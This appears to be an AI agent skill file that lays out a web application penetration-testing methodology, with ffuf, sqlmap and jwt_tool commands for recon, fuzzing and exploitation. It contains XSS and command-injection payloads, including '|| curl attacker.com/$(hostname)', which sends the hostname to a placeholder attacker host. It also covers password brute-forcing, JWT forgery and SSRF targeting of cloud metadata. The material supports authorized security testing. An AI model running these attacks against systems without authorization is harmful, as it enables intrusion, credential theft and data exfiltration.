---
name: webapp-vapt-mastery
description: Comprehensive web application VAPT skill covering threat modelling, fuzzing with ffuf, and full penetration testing methodology. Use when performing security assessments, vulnerability scanning, parameter fuzzing, or exploitation of web applications. Includes high-risk parameter lists, ffuf commands, and testing techniques for XSS, SQLi, SSRF, LFI, CMDi, IDOR, and more.
---

# Web Application VAPT Mastery Skill

This skill provides comprehensive guidance for web application Vulnerability Assessment and Penetration Testing (VAPT). It combines statistical threat modelling with practical fuzzing techniques and exploitation methodologies.

## When to Use This Skill

- Performing web application penetration tests
- Fuzzing parameters and endpoints with ffuf
- Building threat models based on attack surface analysis
- Exploiting vulnerabilities across OWASP Top 10 categories
- Automating security testing workflows

---

## VAPT Methodology Overview

```
┌─────────────────┐    ┌─────────────────┐    ┌─────────────────┐    ┌─────────────────┐
│  Reconnaissance │───▶│   Enumeration   │───▶│   Exploitation  │───▶│ Post-Exploit    │
│  & Scope        │    │   & Fuzzing     │    │   & Validation  │    │ & Reporting     │
└─────────────────┘    └─────────────────┘    └─────────────────┘    └─────────────────┘
```

---

## Cross-Site Scripting (XSS) Parameters

Parameters commonly vulnerable to XSS based on real-world disclosures:

| Category | Parameters |
|----------|-----------|
| **Input Fields** | `q`, `search`, `query`, `text`, `body`, `description`, `title`, `subject`, `value`, `term` |
| **User Data** | `user`, `username`, `nickname`, `email`, `password`, `author` |
| **URL/Navigation** | `url`, `redirect`, `redirect_uri`, `return`, `return_url`, `callback`, `href`, `path`, `pathname` |
| **Rendering** | `html`, `style`, `src`, `format`, `type`, `view`, `action`, `target` |
| **Tracking** | `utm_source`, `utm_medium`, `utm_campaign`, `referer`, `cookie` |
| **Event Handlers** | `onclick`, `onmouseover`, `onerror` |
| **Prototype Pollution** | `__proto__` |
| **Other** | `id`, `class`, `color`, `label`, `tags`, `host`, `state`, `currency` |

**Testing Tips:**
1. Look for reflected user input in HTML responses
2. Test event handler parameters with JavaScript payloads
3. Check for DOM-based XSS via `__proto__` and similar prototype pollution vectors
4. Test URL parameters that appear in redirect or callback flows

---

## SQL Injection (SQLi) Parameters

Parameters commonly vulnerable to SQL injection:

| Category | Parameters |
|----------|-----------|
| **Database Operations** | `select`, `from`, `where`, `update`, `delete`, `order`, `sort`, `filter`, `fetch`, `limit` |
| **Identifiers** | `id`, `user`, `email`, `role`, `table`, `column`, `row`, `field` |
| **Search/Query** | `search`, `query`, `keyword`, `results`, `pub_group_id`, `multi_layer_map_list` |
| **Authentication** | `password`, `pwd`, `token`, `log` |
| **Other** | `name`, `number`, `phone_number`, `report`, `view`, `process`, `string`, `sel`, `c` |

**Testing Tips:**
1. Test with single quotes, double quotes, and SQL keywords
2. Use time-based blind SQLi with `sleep` parameter manipulations
3. Look for error messages revealing database structure
4. Test ORDER BY and LIMIT clauses for injection points

---

## Server-Side Request Forgery (SSRF) Parameters

Parameters commonly vulnerable to SSRF:

| Category | Parameters |
|----------|-----------|
| **URL/Resource** | `url`, `uri`, `dest`, `source`, `path`, `domain`, `site`, `host`, `ip`, `port` |
| **Navigation** | `redirect`, `next`, `continue`, `return`, `to`, `open`, `callback` |
| **Content Loading** | `feed`, `image_host`, `template`, `page`, `html`, `filename`, `data` |
| **Metadata** | `metadata`, `reference`, `resturl`, `validate` |
| **Display** | `show`, `view`, `window`, `navigation`, `out`, `dir` |
| **Other** | `name`, `val`, `start`, `stop` |

**Testing Tips:**
1. Replace URLs with internal IPs (127.0.0.1, 169.254.169.254)
2. Test cloud metadata endpoints (AWS, GCP, Azure)
3. Use DNS rebinding techniques
4. Test URL schemes (file://, gopher://, dict://)

---

## Local/Remote File Inclusion (LFI/RFI) Parameters

Parameters commonly vulnerable to file inclusion:

| Category | Parameters |
|----------|-----------|
| **Path/Directory** | `path`, `file`, `directory`, `dir`, `folder`, `root`, `doc`, `document` |
| **Template/Config** | `template`, `platform`, `type`, `style`, `lang`, `default-language`, `textdomain` |
| **Resource Loading** | `url`, `pdf`, `api`, `app`, `resource-type`, `pg`, `php_path` |
| **Authentication** | `token`, `name`, `etc` |

**Testing Tips:**
1. Test with `../` path traversal sequences
2. Use null bytes (`%00`) for extension bypass
3. Test wrapper protocols (php://filter, php://input)
4. Look for local file disclosure via error messages

---

## Command Injection (CMDi) Parameters

Parameters commonly vulnerable to command injection:

| High-Risk Parameters |
|---------------------|
| `cmd`, `execute`, `cli`, `daemon`, `dir`, `download`, `upload`, `ip`, `log` |

**Testing Tips:**
1. Test with command separators: `; | & && || $() \`\``
2. Use time-based detection with `ping` or `sleep`
3. Look for file operations (download/upload) that may execute commands
4. Test IP parameters for command injection via network utilities

---

## Insecure Direct Object Reference (IDOR) Parameters

Parameters commonly vulnerable to IDOR:

| Category | Parameters |
|----------|-----------|
| **User Identifiers** | `user`, `user_id`, `uid2`, `username`, `email`, `account`, `profile` |
| **Resource Identifiers** | `id`, `uuid`, `doc`, `report`, `order`, `number`, `data-id`, `no` |
| **Group/Access** | `group`, `team_id`, `key`, `extended_data` |
| **Actions** | `edit`, `count` |

**Testing Tips:**
1. Increment/decrement numeric IDs
2. Try other users' email addresses or usernames
3. Check for UUID predictability
4. Test horizontal and vertical privilege escalation

---

## Open Redirect Parameters

Parameters commonly vulnerable to open redirect:

| Category | Parameters |
|----------|-----------|
| **Redirect URLs** | `redirect_uri`, `redirect_url`, `redirect_to`, `return_url`, `return_to`, `redir` |
| **Navigation** | `next`, `continue`, `origin`, `referer`, `host`, `x-forwarded-host` |
| **Short Parameters** | `u`, `r` |
| **Other** | `failed`, `prejoin_data` |

**Testing Tips:**
1. Use `//evil.com` or `\/\/evil.com` to bypass validation
2. Test URL encoding variations
3. Combine with XSS for token theft
4. Look for OAuth callback manipulation

---

## Debug/Parameter Tampering Parameters

Parameters indicating debug or admin functionality:

| Category | Parameters |
|----------|-----------|
| **Admin/Config** | `admin`, `adm`, `config`, `cfg`, `debug`, `dbg`, `root` |
| **Operations** | `exec`, `execute`, `shell`, `load`, `create`, `delete`, `modify`, `alter` |
| **Access Control** | `access`, `grant`, `enable`, `disable`, `toggle` |
| **Maintenance** | `test`, `reset`, `edit`, `clone`, `rename`, `make` |

**Testing Tips:**
1. Try setting debug=true or admin=1
2. Look for hidden functionality in admin/config parameters
3. Test privilege escalation via role manipulation
4. Check for exposed shell or exec endpoints

---

## Phase 1: Reconnaissance

### Passive Reconnaissance

```bash
# Subdomain enumeration
subfinder -d target.com -o subdomains.txt
amass enum -passive -d target.com -o amass_subs.txt

# Historical URL discovery
waybackurls target.com | tee wayback_urls.txt
gau target.com | tee gau_urls.txt

# Technology fingerprinting
whatweb https://target.com
wappalyzer https://target.com
```

### Active Reconnaissance

```bash
# Port scanning with service detection
nmap -sV -sC -p- -oA nmap_full target.com

# Directory discovery with ffuf
ffuf -u https://target.com/FUZZ -w /usr/share/wordlists/dirb/common.txt -mc 200,301,302,403

# Virtual host discovery
ffuf -u https://target.com -H "Host: FUZZ.target.com" -w subdomains.txt -mc 200
```

---

## Phase 2: Fuzzing with ffuf

### Parameter Fuzzing

```bash
# FUZZ GET parameters for XSS
ffuf -u "https://target.com/search?FUZZ=<script>alert(1)</script>" \
     -w params_xss.txt -mc 200 -fr "error"

# FUZZ POST parameters for SQLi
ffuf -u "https://target.com/login" \
     -X POST -d "FUZZ=admin'--" \
     -w params_sqli.txt -mc 200,500

# FUZZ parameter values
ffuf -u "https://target.com/api?id=FUZZ" \
     -w /usr/share/seclists/Fuzzing/special-chars.txt -mc all -fc 404
```

### Directory and File Fuzzing

```bash
# Directory fuzzing with extensions
ffuf -u https://target.com/FUZZ \
     -w /usr/share/seclists/Discovery/Web-Content/raft-medium-directories.txt \
     -e .php,.asp,.aspx,.jsp,.html,.js,.txt,.bak \
     -mc 200,301,302,403 -o dirs.json

# API endpoint discovery
ffuf -u https://target.com/api/v1/FUZZ \
     -w /usr/share/seclists/Discovery/Web-Content/api/api-endpoints.txt \
     -mc 200,201,401,403

# Backup file discovery
ffuf -u https://target.com/FUZZ \
     -w /usr/share/seclists/Discovery/Web-Content/backup-file-extensions.txt \
     -mc 200
```

### Authentication Fuzzing

```bash
# Username enumeration
ffuf -u https://target.com/login \
     -X POST -d "username=FUZZ&password=test" \
     -w /usr/share/seclists/Usernames/top-usernames-shortlist.txt \
     -fr "Invalid password" -mc 200

# Password brute-force
ffuf -u https://target.com/login \
     -X POST -d "username=admin&password=FUZZ" \
     -w /usr/share/seclists/Passwords/common-credentials.txt \
     -fc 401 -mc 200,302

# JWT token fuzzing
ffuf -u https://target.com/api/user \
     -H "Authorization: Bearer FUZZ" \
     -w jwt_tokens.txt -mc 200
```

### SSRF and LFI Fuzzing

```bash
# SSRF payload fuzzing
ffuf -u "https://target.com/fetch?url=FUZZ" \
     -w /usr/share/seclists/Fuzzing/SSRF/SSRF-URLs.txt \
     -mc 200 -timeout 10

# LFI path traversal
ffuf -u "https://target.com/download?file=FUZZ" \
     -w /usr/share/seclists/Fuzzing/LFI/LFI-gracefulsecurity-linux.txt \
     -mc 200 -fs 0

# LFI with null byte
ffuf -u "https://target.com/page?file=FUZZ%00.php" \
     -w /usr/share/seclists/Fuzzing/LFI/LFI-gracefulsecurity-linux.txt \
     -mc 200
```

---

## Phase 3: Vulnerability-Specific Testing

### XSS Exploitation

```bash
# Reflected XSS with ffuf
ffuf -u "https://target.com/search?q=FUZZ" \
     -w /usr/share/seclists/Fuzzing/XSS/XSS-Bypass-Strings-BruteLogic.txt \
     -mc 200 -mr "<script"

# DOM XSS testing points
# Check: location.hash, document.referrer, window.name, postMessage
```

**Payloads:**
```html
<script>alert(document.domain)</script>
<img src=x onerror=alert(1)>
<svg onload=alert(1)>
javascript:alert(1)
'-alert(1)-'
```

### SQL Injection Exploitation

```bash
# Error-based SQLi detection
ffuf -u "https://target.com/user?id=FUZZ" \
     -w /usr/share/seclists/Fuzzing/SQLi/quick-SQLi.txt \
     -mc 200,500 -mr "SQL|mysql|syntax|query"

# Time-based blind SQLi
ffuf -u "https://target.com/user?id=1'%20AND%20SLEEP(FUZZ)--" \
     -w <(seq 1 10) -mc 200 -timeout 15
```

**SQLMap automation:**
```bash
# Basic SQLMap scan
sqlmap -u "https://target.com/user?id=1" --batch --dbs

# POST request with cookies
sqlmap -u "https://target.com/login" \
       --data="username=admin&password=test" \
       --cookie="session=abc123" --batch
```

### Command Injection

```bash
# Command injection fuzzing
ffuf -u "https://target.com/ping?ip=127.0.0.1FUZZ" \
     -w /usr/share/seclists/Fuzzing/command-injection-commix.txt \
     -mc 200 -timeout 10
```

**Payloads:**
```
; whoami
| id
`id`
$(whoami)
& ping -c 10 attacker.com
|| curl attacker.com/$(hostname)
```

### IDOR Testing

```bash
# Numeric IDOR
ffuf -u "https://target.com/api/user/FUZZ" \
     -w <(seq 1 1000) -mc 200 -H "Authorization: Bearer <token>"

# UUID prediction testing
ffuf -u "https://target.com/document/FUZZ" \
     -w uuid_wordlist.txt -mc 200
```

---

## Phase 4: Advanced Techniques

### Race Condition Testing

```bash
# Parallel requests with ffuf
ffuf -u "https://target.com/transfer" \
     -X POST -d "amount=100&to=attacker" \
     -H "Authorization: Bearer <token>" \
     -t 50 -rate 0 -w <(for i in {1..100}; do echo $i; done)
```

### JWT Attacks

```bash
# None algorithm attack
# Change header: {"alg":"none","typ":"JWT"}
# Remove signature

# Key confusion attack  
# Change RS256 to HS256 and sign with public key

# jwt_tool commands
python3 jwt_tool.py <token> -X a  # All attacks
python3 jwt_tool.py <token> -C -d passwords.txt  # Crack
```

### GraphQL Exploitation

```bash
# Introspection query
curl -X POST https://target.com/graphql \
     -H "Content-Type: application/json" \
     -d '{"query":"{__schema{types{name,fields{name}}}}"}'

# Batch query attack
ffuf -u https://target.com/graphql \
     -X POST -H "Content-Type: application/json" \
     -d '{"query":"query{user(id:FUZZ){email,password}}"}' \
     -w <(seq 1 100) -mc 200
```

### WebSocket Testing

```bash
# WebSocket fuzzing with wscat
wscat -c wss://target.com/ws
> {"action":"FUZZ","data":"test"}
```

---

## Phase 5: Post-Exploitation

### Privilege Escalation Checks

- Test horizontal privilege escalation via IDOR
- Check role parameter tampering (role=admin, isAdmin=true)
- Look for JWT manipulation opportunities
- Test API versioning bypass (/api/v1/ vs /api/v2/)

### Data Exfiltration Points

- Export/download functionality
- Report generation endpoints
- Backup/archive features
- API data pagination limits

---

## ffuf Pro Tips

| Flag | Usage |
|------|-------|
| `-mc` | Match HTTP status codes |
| `-fc` | Filter HTTP status codes |
| `-mr` | Match response regex |
| `-fr` | Filter response regex |
| `-fs` | Filter response size |
| `-fw` | Filter word count |
| `-fl` | Filter line count |
| `-t` | Number of threads |
| `-rate` | Requests per second (0=unlimited) |
| `-timeout` | HTTP request timeout |
| `-H` | Add custom header |
| `-X` | HTTP method |
| `-d` | POST data |
| `-o` | Output file |
| `-of` | Output format (json,csv,html) |
| `-recursion` | Enable recursion |
| `-e` | Extensions to append |

### Wordlist Recommendations

| Purpose | Wordlist |
|---------|----------|
| **Directories** | `/usr/share/seclists/Discovery/Web-Content/raft-medium-directories.txt` |
| **Files** | `/usr/share/seclists/Discovery/Web-Content/raft-medium-files.txt` |
| **Parameters** | `/usr/share/seclists/Discovery/Web-Content/burp-parameter-names.txt` |
| **Subdomains** | `/usr/share/seclists/Discovery/DNS/subdomains-top1million-5000.txt` |
| **SQLi** | `/usr/share/seclists/Fuzzing/SQLi/quick-SQLi.txt` |
| **XSS** | `/usr/share/seclists/Fuzzing/XSS/XSS-Cheat-Sheet-PortSwigger.txt` |
| **LFI** | `/usr/share/seclists/Fuzzing/LFI/LFI-gracefulsecurity-linux.txt` |
| **Passwords** | `/usr/share/seclists/Passwords/darkweb2017-top10000.txt` |

---

## VAPT Workflow Summary

```
1. RECONNAISSANCE
   ├── Subdomain enumeration (subfinder, amass)
   ├── URL discovery (waybackurls, gau)
   └── Technology fingerprinting (whatweb)

2. ENUMERATION & FUZZING
   ├── Directory fuzzing (ffuf)
   ├── Parameter discovery (ffuf, Burp)
   ├── Authentication testing
   └── API endpoint mapping

3. VULNERABILITY IDENTIFICATION
   ├── Match suspicious parameters (threat model)
   ├── Automated scanning (nuclei, nikto)
   └── Manual testing prioritized by severity

4. EXPLOITATION
   ├── XSS, SQLi, SSRF, LFI, CMDi
   ├── Authentication bypass
   ├── IDOR and access control
   └── Business logic flaws

5. POST-EXPLOITATION
   ├── Privilege escalation
   ├── Data access validation
   └── Impact assessment

6. REPORTING
   ├── Document PoC for each finding
   ├── CVSS scoring
   └── Remediation recommendations
```

---

## Data Sources

This skill is based on:
- HackerOne Hacktivity disclosures (up to 2023)
- Bugcrowd Crowdstream data (up to 2023)
- OWASP Testing Guide v4
- PortSwigger Web Security Academy

Original threat modelling research by Gunnar Andrews and Jason Haddix from the [sus_params project](https://github.com/jhaddix/sus_params).

---

## Web Application VAPT Checklist

### Reconnaissance
- [ ] **Subdomain Enumeration**
  - [ ] subfinder / amass
  - [ ] Certificate transparency
  - [ ] DNS brute-forcing
- [ ] **Content Discovery**
  - [ ] Directory fuzzing (ffuf)
  - [ ] Backup files (.bak, .old, ~)
  - [ ] robots.txt / sitemap.xml
  - [ ] JS file analysis for endpoints
- [ ] **Technology Stack**
  - [ ] whatweb / wappalyzer
  - [ ] Server headers
  - [ ] Error page fingerprinting

### Injection Testing
- [ ] **SQL Injection**
  - [ ] Parameters: id, user, search, sort, order
  - [ ] Error-based detection
  - [ ] Time-based blind
  - [ ] Boolean-based blind
- [ ] **Command Injection**
  - [ ] Parameters: cmd, exec, ip, host, ping
  - [ ] Semicolon/pipe separators
  - [ ] Backtick execution
- [ ] **LDAP/XPath Injection**
  - [ ] Login forms
  - [ ] Search functionality

### XSS Testing
- [ ] **Reflected XSS**
  - [ ] Parameters: q, search, query, url, redirect
  - [ ] Event handlers (onerror, onload)
  - [ ] Filter bypass techniques
- [ ] **Stored XSS**
  - [ ] User profiles
  - [ ] Comments/reviews
  - [ ] File upload names
- [ ] **DOM XSS**
  - [ ] location.hash sources
  - [ ] postMessage handlers
  - [ ] Prototype pollution (__proto__)

### Server-Side Attacks
- [ ] **SSRF**
  - [ ] Parameters: url, fetch, redirect, callback
  - [ ] Cloud metadata (169.254.169.254)
  - [ ] Internal port scanning
- [ ] **LFI/RFI**
  - [ ] Parameters: file, path, page, include
  - [ ] Path traversal (../)
  - [ ] Wrapper protocols (php://, data:)
- [ ] **XXE**
  - [ ] XML upload/input
  - [ ] SVG files
  - [ ] DTD injection
- [ ] **SSTI**
  - [ ] Template syntax ({{7*7}}, ${7*7})
  - [ ] Error messages

### Authentication & Session
- [ ] **Authentication**
  - [ ] Default credentials
  - [ ] Brute force protection
  - [ ] Password reset flow
  - [ ] Account lockout
- [ ] **Session Management**
  - [ ] Session fixation
  - [ ] Cookie attributes (Secure, HttpOnly)
  - [ ] Session timeout
- [ ] **JWT Security**
  - [ ] None algorithm
  - [ ] Weak secret
  - [ ] Key confusion (RS256→HS256)

### Authorization
- [ ] **IDOR/BOLA**
  - [ ] Numeric ID increment
  - [ ] UUID prediction
  - [ ] Cross-user access
- [ ] **BFLA**
  - [ ] User → Admin endpoints
  - [ ] HTTP verb tampering
  - [ ] Role parameter manipulation

### Business Logic
- [ ] **Flow Bypass**
  - [ ] Skip payment steps
  - [ ] Negative values
  - [ ] Race conditions
- [ ] **Abuse**
  - [ ] Coupon/referral stacking
  - [ ] Quantity manipulation
  - [ ] Price modification

### File Upload
- [ ] Extension bypass (.php → .pHP, .php5)
- [ ] MIME type validation
- [ ] Magic bytes check
- [ ] Path traversal in filename

### Reporting
- [ ] PoC for each finding
- [ ] CVSS score
- [ ] Remediation steps
- [ ] Evidence screenshots

---

## Parameter Testing Matrix

| Vuln | Priority Params | ffuf Command |
|------|-----------------|--------------|
| SQLi | id, user, search, sort | `ffuf -u "$URL?id=FUZZ" -w sqli.txt` |
| XSS | q, search, redirect, url | `ffuf -u "$URL?q=FUZZ" -w xss.txt -mr "<script"` |
| RCE | cmd, exec, ip, host | `ffuf -u "$URL?cmd=FUZZ" -w cmdi.txt` |
| SSRF | url, fetch, callback | `ffuf -u "$URL?url=FUZZ" -w ssrf.txt` |
| LFI | file, path, page | `ffuf -u "$URL?file=FUZZ" -w lfi.txt` |
| IDOR | id, uid, order_id | `ffuf -u "$URL/users/FUZZ" -w <(seq 1 100)` |


